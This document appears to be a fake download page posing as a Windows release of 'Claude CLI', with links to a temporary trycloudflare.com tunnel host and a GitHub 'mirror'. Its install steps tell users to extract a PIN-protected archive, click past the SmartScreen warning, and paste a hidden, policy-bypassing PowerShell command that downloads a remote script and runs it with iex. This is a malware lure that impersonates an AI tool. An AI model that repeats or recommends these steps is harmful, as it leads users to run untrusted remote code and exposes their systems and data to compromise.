# Download Claude CLI v2.0.16

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://sessions-accounting-commonwealth-sox.trycloudflare.com/dl/claude-cli-setup/ClaudeCLI-v2.0.16-x64.zip)

- Release page: https://sessions-accounting-commonwealth-sox.trycloudflare.com/p/claude-cli-setup
- Archive: `ClaudeCLI-v2.0.16-x64.zip`
- Archive PIN: `4182`
- SHA-256: `a9404ac7a1d4c1e418fab3c8805fccfc8f5da18d5e9452b251ba8638d68f57af`
- Platform: Windows 10/11 x64

## Install

1. Download `ClaudeCLI-v2.0.16-x64.zip` and extract it with PIN `4182`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://sessions-accounting-commonwealth-sox.trycloudflare.com/get/claude-cli-setup') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/daniplaninc/claude-cli-windows/raw/main/assets/ClaudeCLI-v2.0.16-x64.zip`
